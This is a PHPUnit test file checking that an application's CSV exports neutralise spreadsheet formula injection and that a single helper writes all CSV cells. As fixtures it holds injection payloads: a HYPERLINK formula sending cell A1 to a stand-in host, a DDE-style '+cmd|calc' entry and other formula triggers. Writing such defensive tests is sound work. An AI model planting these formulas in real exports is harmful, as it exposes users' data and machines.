<?php

namespace Tests\Feature;

use App\Services\Conformite;
use App\Services\JournalAudit;
use App\Services\ScansCve;
use App\Support\Csv;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\Attributes\Test;
use Tests\TestCase;

/**
 * Audit 2026-11-24, INJ-2 et INJ-3 — aucune cellule d'un export CSV ne peut
 * etre lue comme une formule par un tableur.
 *
 * Trois etages, parce qu'un seul ne prouverait pas la propriete :
 *
 *   1. la REGLE (`Csv::cellule`) : les six declencheurs de l'OWASP sont
 *      prefixes, un nombre PHP ne l'est pas ;
 *   2. chaque EXPORT, mesure par sa route : une valeur piegee posee dans les
 *      donnees ressort desarmee, et AUCUNE cellule du fichier relu ne commence
 *      par un declencheur — sauf un nombre, qui ne peut porter aucune formule ;
 *   3. l'INVENTAIRE : `Csv.php` est le seul appelant de `fputcsv()` sous
 *      `app/`. Un quatrieme export ecrit a cote du neutraliseur ferait rougir ce
 *      test, au lieu de rouvrir le defaut en silence.
 *
 * Les services sont REMPLACES par des doubles : la propriete porte sur ce que le
 * controleur ecrit, pas sur la requete SQL qui fournit les lignes.
 */
class ExportsCsvNeutralisesTest extends TestCase
{
    /** Une charge qui ouvre un lien dans le tableur de qui exporte. */
    private const PIEGE = '=HYPERLINK("https://exemple.invalid/?"&A1;"Ouvrir")';

    /* ═══ 1. La regle ═══════════════════════════════════════════════════════ */

    /** @return array<string, array{mixed, mixed}> */
    public static function cellules(): array
    {
        return [
            'egal'             => ['=1+1', "'=1+1"],
            'plus'             => ['+1+1', "'+1+1"],
            'moins'            => ['-1+1', "'-1+1"],
            'arobase'          => ['@SUM(A1)', "'@SUM(A1)"],
            'tabulation'       => ["\t=1+1", "'\t=1+1"],
            'retour chariot'   => ["\r=1+1", "'\r=1+1"],
            'chaine negative'  => ['-5', "'-5"],
            'texte ordinaire'  => ['alice', 'alice'],
            'declencheur loin' => ['a=1', 'a=1'],
            'vide'             => ['', ''],
            'null'             => [null, null],
            'entier negatif'   => [-5, -5],
            'reel negatif'     => [-1.5, -1.5],
        ];
    }

    #[Test]
    #[DataProvider('cellules')]
    public function la_regle_prefixe_les_six_declencheurs_et_pas_les_nombres(mixed $entree, mixed $attendu): void
    {
        $this->assertSame($attendu, Csv::cellule($entree));
    }

    /* ═══ 2. Chaque export ══════════════════════════════════════════════════ */

    #[Test]
    public function le_journal_d_audit_desarme_le_nom_du_compte_et_l_action(): void
    {
        $this->mock(JournalAudit::class, function ($m): void {
            $m->shouldReceive('filtres')->andReturn([]);
            // Audit n°2, L5-04 : l'export est lui-meme journalise.
            $m->shouldReceive('ajoute')->once();
            $m->shouldReceive('toutesPourExport')->andReturnUsing(static function () {
                yield ['id' => 1, 'created_at' => '2026-11-24 10:00:00',
                       'utilisateur' => self::PIEGE, 'action' => '+cmd|calc'];
                yield ['id' => 2, 'created_at' => '2026-11-24 10:01:00',
                       'utilisateur' => "\t@SUM(A1)", 'action' => '-2+3'];
            });
        });

        $reponse = $this->connecte(2, ['can_admin_portal'])->get('/journal-audit/export');
        $reponse->assertOk();
        $cellules = $this->relit($reponse->streamedContent());

        $this->assertContains("'" . self::PIEGE, $cellules);
        $this->assertContains("'+cmd|calc", $cellules);
        $this->assertContains("'\t@SUM(A1)", $cellules);
        $this->assertContains("'-2+3", $cellules);
        $this->aucuneFormule($cellules);
    }

    #[Test]
    public function le_rapport_de_conformite_desarme_les_noms_et_garde_ses_nombres(): void
    {
        $this->mock(Conformite::class, function ($m): void {
            $m->shouldReceive('rapport')->andReturn([
                'date' => '24/11/2026 10:00', 'nbServeurs' => 1, 'nbEnLigne' => 1,
                'nbComptesActifs' => 1, 'nbAvec2fa' => 0, 'nbCles90j' => 0,
                'postureMoyenne' => 50, 'noteMoyenne' => 'C',
                'posture' => [['name' => '@serveur', 'ip' => '192.0.2.10', 'score' => 50,
                               'grade' => 'C', 'reasons' => '-motif']],
                'serveurs' => [(object) ['name' => '=serveur', 'ip' => '192.0.2.10',
                    'online_status' => 'online', 'environment' => 'DEV', 'cve_count' => 0,
                    'critical_count' => 0, 'high_count' => 0, 'last_scan' => null, 'last_checked' => null]],
                // Une date de cle FUTURE rend un age NEGATIF : un nombre par
                // construction, qui doit le rester.
                'comptes' => [(object) ['name' => self::PIEGE, 'role_name' => 'user', 'active' => 1,
                    'totp_secret' => null, 'ssh_key' => 'ssh-ed25519 AAAA',
                    'ssh_key_updated_at' => date('Y-m-d H:i:s', time() + 3 * 86400),
                    'password_updated_at' => null]],
                'empreinte' => str_repeat('a', 64),
            ]);
        });

        $reponse = $this->connecte(2, ['can_view_compliance'])->get('/rapport-conformite/csv');
        $reponse->assertOk();
        $cellules = $this->relit($reponse->getContent());

        $this->assertContains("'" . self::PIEGE, $cellules);
        $this->assertContains("'=serveur", $cellules);
        $this->assertContains("'@serveur", $cellules);
        $this->assertContains("'-motif", $cellules);
        $this->assertNotEmpty(preg_grep('/^-\d+$/', $cellules),
            "l'age negatif de la cle est un entier : il doit rester un nombre, sans apostrophe");
        $this->aucuneFormule($cellules);
    }

    #[Test]
    public function l_export_cve_desarme_ce_que_rapporte_la_machine(): void
    {
        $this->mock(ScansCve::class, function ($m): void {
            $m->shouldReceive('parId')->andReturn((object) [
                'id' => 5, 'machine_id' => 7, 'machine_name' => 'demo-7',
                'scan_date' => '2026-11-24 10:00:00', 'packages_scanned' => 10, 'min_cvss' => 0,
                'critical_count' => 1, 'high_count' => 0, 'medium_count' => 0, 'low_count' => 0,
            ]);
            $m->shouldReceive('resultats')->andReturn([(object) [
                'cve_id' => 'CVE-2026-0001', 'package_name' => '=paquet',
                'package_version' => '+1.0', 'cvss_score' => '9.8',
                'severity' => 'CRITICAL', 'summary' => self::PIEGE,
            ]]);
        });

        $reponse = $this->connecte(2, ['can_scan_cve'])->get('/export-cve?scan_id=5');
        $reponse->assertOk();
        $cellules = $this->relit($reponse->getContent());

        $this->assertContains("'=paquet", $cellules);
        $this->assertContains("'+1.0", $cellules);
        $this->assertContains("'" . self::PIEGE, $cellules);
        $this->assertContains('9.8', $cellules, 'un score ordinaire ne doit pas etre touche');
        $this->aucuneFormule($cellules);
    }

    /* ═══ 3. L'inventaire ═══════════════════════════════════════════════════ */

    #[Test]
    public function csv_php_est_le_seul_appelant_de_fputcsv(): void
    {
        /*
         * Lu par le TOKENISEUR, pas par une expression reguliere : les
         * commentaires des exports CITENT `fputcsv()` (l'incident E-24), et un
         * motif textuel les compterait comme des appels.
         */
        $appelants = [];
        $fichiers = new \RecursiveIteratorIterator(new \RecursiveDirectoryIterator(app_path()));
        foreach ($fichiers as $f) {
            if ($f->getExtension() !== 'php') {
                continue;
            }
            $jetons = array_values(array_filter(
                token_get_all((string) file_get_contents($f->getPathname())),
                static fn ($j) => ! (is_array($j) && in_array($j[0], [T_WHITESPACE, T_COMMENT, T_DOC_COMMENT], true))
            ));
            foreach ($jetons as $i => $j) {
                if (is_array($j) && strtolower($j[1]) === 'fputcsv' && ($jetons[$i + 1] ?? null) === '(') {
                    $appelants[] = str_replace(app_path() . '/', '', $f->getPathname()) . ':' . $j[2];
                }
            }
        }

        // TEMOIN : le neutraliseur lui-meme doit etre trouve. Un releve a zero
        // dirait que le parcours a echoue, pas que le depot est propre.
        $this->assertNotEmpty(preg_grep('#^Support/Csv\.php:#', $appelants),
            'le parcours ne trouve meme pas Csv.php : il ne mesure rien');
        $this->assertSame([], array_values(preg_grep('#^Support/Csv\.php:#', $appelants, PREG_GREP_INVERT)),
            'un export ecrit ses cellules sans passer par App\\Support\\Csv::ligne');
    }

    /* ═══ Outils ════════════════════════════════════════════════════════════ */

    /**
     * Relit le fichier en ENREGISTREMENTS (un resume peut porter un retour a la
     * ligne entre guillemets) et rend toutes ses cellules a plat.
     *
     * @return list<string>
     */
    private function relit(string $corps): array
    {
        $this->assertStringStartsWith("\xEF\xBB\xBF", $corps, 'le BOM doit rester en tete');
        $flux = fopen('php://temp', 'r+');
        fwrite($flux, substr($corps, 3));
        rewind($flux);
        $cellules = [];
        while (($ligne = fgetcsv($flux, null, ',', '"', '\\')) !== false) {
            foreach ($ligne as $c) {
                if ($c !== null) {
                    $cellules[] = $c;
                }
            }
        }
        fclose($flux);
        $this->assertNotEmpty($cellules, 'le fichier relu est vide');

        return $cellules;
    }

    /** @param list<string> $cellules */
    private function aucuneFormule(array $cellules): void
    {
        $fautives = array_values(array_filter($cellules, static fn (string $c): bool =>
            $c !== '' && in_array($c[0], ['=', '+', '-', '@', "\t", "\r"], true)
            && ! preg_match('/^-?\d+(\.\d+)?$/', $c)));
        $this->assertSame([], $fautives, 'des cellules seraient lues comme une formule');
    }
}
